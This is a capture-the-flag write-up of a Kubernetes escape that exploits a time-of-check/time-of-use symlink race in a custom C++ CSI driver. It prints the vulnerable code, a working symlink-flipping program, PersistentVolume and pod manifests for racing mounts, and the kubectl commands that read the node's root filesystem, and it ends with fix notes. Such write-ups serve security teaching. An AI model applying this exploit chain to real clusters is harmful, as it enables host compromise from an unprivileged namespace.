# kumbernetes — AlphaCTF 2026

**Category:** Binary Exploitation  
**Points:** 1,000  
**Author:** derrm  
**Flag:** `Alphactf{madirch_rohk_fahm_w_tktb_kuberernetes_plugins_whdk}`

> "i always spell it wrong."

`kumbernetes` was a Kubernetes escape challenge. We got a kubeconfig, a CSI
driver written in C++, and a namespace where we could create pods and
PersistentVolumes. The goal was to go from "a pod in my namespace" to the node
filesystem, where `/root/flag` was waiting.

This is the full path: the permissions we started with, the bug in
`NodePublishVolume`, the symlink race, and the moment two pods came back with
the host root mounted at `/m`.

---

## 1. What we were given

The handout was `pwn_kumbernetes.tar.gz` (5.4 KB). It contained:

```text
pwn_kumbernetes/
├── CSI.MD
└── csi_volumed.cpp
```

`CSI.MD` describes a small CSI driver called `csi.vol.io`:

- volumes are plain directories under `/var/lib/csi-volumes/<volume-id>` on the node;
- pods can mount the whole volume or a subdirectory via `volumeAttributes.subPath`;
- the driver is a single C++17 binary, no external state;
- the driver pod sees the node root at `/host` (read-only), so internally
  volumes live at `/host/var/lib/csi-volumes/<volume-id>`.

The instancer gave us a kubeconfig. After downloading it:

```bash
curl -sSL -o connection.yaml '<instancer download url>'
export KUBECONFIG=$PWD/connection.yaml
kubectl auth whoami
kubectl auth can-i --list
```

We had create/delete on PersistentVolumes and create/exec on pods in our own
namespace. Pod Security Admission was `baseline`, so `hostPath` volumes were
blocked. A ValidatingAdmissionPolicy additionally forced every PV to use
`spec.csi.driver: csi.vol.io`. That left exactly one road: talk to the CSI
driver through a PersistentVolume.

---

## 2. The driver bug

The interesting function is `NodePublishVolume` in `csi_volumed.cpp`:

```cpp
grpc::Status NodePublishVolume(grpc::ServerContext *,
                               const csins::NodePublishVolumeRequest *req,
                               csins::NodePublishVolumeResponse *) override {
    std::lock_guard<std::mutex> lk(g_mu);
    auto e = g_catalog.find(req->volume_id());
    if (e == g_catalog.end()) {
        return grpc::Status(grpc::StatusCode::NOT_FOUND, "volume unavailable");
    }

    auto vc = req->volume_context();
    auto sp = vc.find("subPath");
    std::string raw = sp == vc.end() ? e->second : e->second + "/" + sp->second;

    char resolved[PATH_MAX];
    if (!realpath(raw.c_str(), resolved)) {
        return grpc::Status(grpc::StatusCode::NOT_FOUND, "volume unavailable");
    }
    if (!inside_root(e->second, resolved)) {
        return grpc::Status(grpc::StatusCode::PERMISSION_DENIED, "volume unavailable");
    }

    logf("resolved=%s source=%s", resolved, raw.c_str());

    return mount_bind(raw, req->target_path());
}
```

There are two problems, and they compound:

1. **TOCTOU.** The code resolves `raw` with `realpath()`, checks that the
   resolved path is inside the volume, then passes the *original* `raw` path
   to `mount_bind()`. `raw` still contains the user-controlled `subPath`
   component. Anything that changes what `raw` points to between `realpath()`
   and `mount()` changes what gets mounted.
2. **`inside_root()` re-resolves an already-canonical path.** It calls
   `realpath()` again on `resolved`, which is already absolute and symlink-free.
   Only the first resolution matters, so the check is exactly as racy as the
   mount.

The window is not tiny: between the check and the mount there is a `logf()`
with `fflush(stderr)` and a `mkpath()` that creates the target directory. That
is plenty of time to flip a symlink from another pod.

There was a second gift: the deployed driver did **not** actually enforce the
read-only remount. Inside a pod, `/proc/self/mountinfo` showed the source path
and volume handle:

```text
/var/lib/csi-volumes/bd1520e3-8e11-4959-b353-89dcc5ac403b /data rw ... - overlay
```

So a dynamically provisioned volume was writable from inside the pod, and we
could plant a symlink in it.

---

## 3. Getting a writable volume and the handle

We created a PVC with the `vol-zero` StorageClass and a pod that mounted it:

```yaml
apiVersion: v1
kind: PersistentVolumeClaim
metadata: {name: data}
spec:
  storageClassName: vol-zero
  accessModes: [ReadWriteOnce]
  resources: {requests: {storage: 1Gi}}
---
apiVersion: v1
kind: Pod
metadata: {name: app2}
spec:
  containers:
  - name: c
    image: busybox:1.36
    imagePullPolicy: IfNotPresent
    command: ["sh", "-c", "sleep 3600"]
    volumeMounts:
    - {name: d, mountPath: /data}
  volumes:
  - {name: d, persistentVolumeClaim: {claimName: data}}
```

From inside the pod:

```bash
cat /proc/self/mountinfo | grep /data
# /var/lib/csi-volumes/bd1520e3-8e11-4959-b353-89dcc5ac403b /data rw ...
echo hello > /data/probe.txt   # works, despite the advertised read-only mount
```

That gave us both the volume handle and write access to the volume.

---

## 4. The exploit

### 4.1 The flipper

We planted a small static binary in the volume. It atomically flips a symlink
called `racer` between a safe in-volume directory (`ds`) and `/host`, using
`symlink()` + `rename()`:

```c
#define _GNU_SOURCE
#include <unistd.h>
#include <signal.h>

int main(int argc, char **argv) {
    const char *racer = "/data/racer";
    const char *tmp   = "/data/.racer_tmp";
    const char *safe  = "ds";
    const char *esc   = (argc > 1) ? argv[1] : "/host";

    signal(SIGPIPE, SIG_IGN);
    for (;;) {
        if (symlink(safe, tmp) == 0) rename(tmp, racer);
        if (symlink(esc,  tmp) == 0) rename(tmp, racer);
    }
}
```

`ds` is a real directory inside the volume, so when the driver resolves
`racer` at that instant, `realpath()` returns something inside the volume and
the check passes. When the link points at `/host`, the check fails — but a
racing publish that already passed the check will `mount()` the path while it
points at `/host`.

### 4.2 The static PV

We created a PV that reuses the volume handle and uses `subPath: racer`:

```yaml
apiVersion: v1
kind: PersistentVolume
metadata:
  name: t3eab-race
spec:
  capacity: {storage: 1Gi}
  accessModes: [ReadWriteOnce]
  storageClassName: vol-zero
  persistentVolumeReclaimPolicy: Retain
  csi:
    driver: csi.vol.io
    volumeHandle: bd1520e3-8e11-4959-b353-89dcc5ac403b
    volumeAttributes:
      subPath: racer
```

### 4.3 Racing the mount

Each pod that mounts the PV causes kubelet to call `NodePublishVolume`. We
created sixteen pods that all mounted the same claim and all landed on the
same node (`shared-agent`):

```yaml
apiVersion: v1
kind: Pod
metadata: {name: race-02}
spec:
  nodeSelector:
    kubernetes.io/hostname: shared-agent
  containers:
  - name: c
    image: busybox:1.36
    imagePullPolicy: IfNotPresent
    command: ["sh", "-c", "sleep 600"]
    volumeMounts:
    - {name: m, mountPath: /m}
  volumes:
  - {name: m, persistentVolumeClaim: {claimName: pvc-race}}
```

The flipper ran continuously in `app2`. Sixteen publishes, a symlink changing
on every iteration, and a check-then-mount window wide enough to drive a
container through. Two of the pods won the race:

```bash
for i in $(seq -w 1 14); do
  kubectl exec race-$i -- sh -c 'ls /m 2>&1 | head'
done
```

`race-02` and `race-12` came back with the node root at `/m`:

```text
/m
├── bin
├── etc
├── root
└── var/lib/csi-volumes
```

### 4.4 The flag

```bash
kubectl exec race-02 -- sh -c 'cat /m/root/flag'
```

```text
Alphactf{madirch_rohk_fahm_w_tktb_kuberernetes_plugins_whdk}
```

"Madirch rohk fahm w tktb kumbernetes plugins" — roughly, "do you want me to
explain it to you, or write the Kubernetes plugins for you?" Fair.

---

## 5. Why it worked

The chain in one line: **a user-controlled symlink in a writable volume was
resolved for the security check but not for the mount.**

- Pod Security Admission blocked `hostPath`, but the CSI driver is *supposed*
  to be the trusted component that mounts things. We did not need `hostPath`;
  we needed the driver to mount the wrong path.
- The driver's `inside_root()` check was correct in isolation, but it guarded
  a different string than the one that got mounted.
- The deployed driver did not enforce `MS_RDONLY`, so the volume was writable
  and we could create the symlink in the first place.
- `/proc/self/mountinfo` handed us the volume handle and source path.

## 6. Fix notes

- Mount the canonical path (`resolved`), not the original (`raw`).
- Use `openat2()` with `RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS`, or `openat()`
  the resolved path and mount via `/proc/self/fd/<fd>`, so the path cannot be
  swapped after the check.
- Actually enforce the `MS_RDONLY` remount (the deployed build clearly did not).
- Do not pass user-controlled path components through `realpath()` + `mount()`.
  Resolve once, then use the resolved file descriptor for the mount.
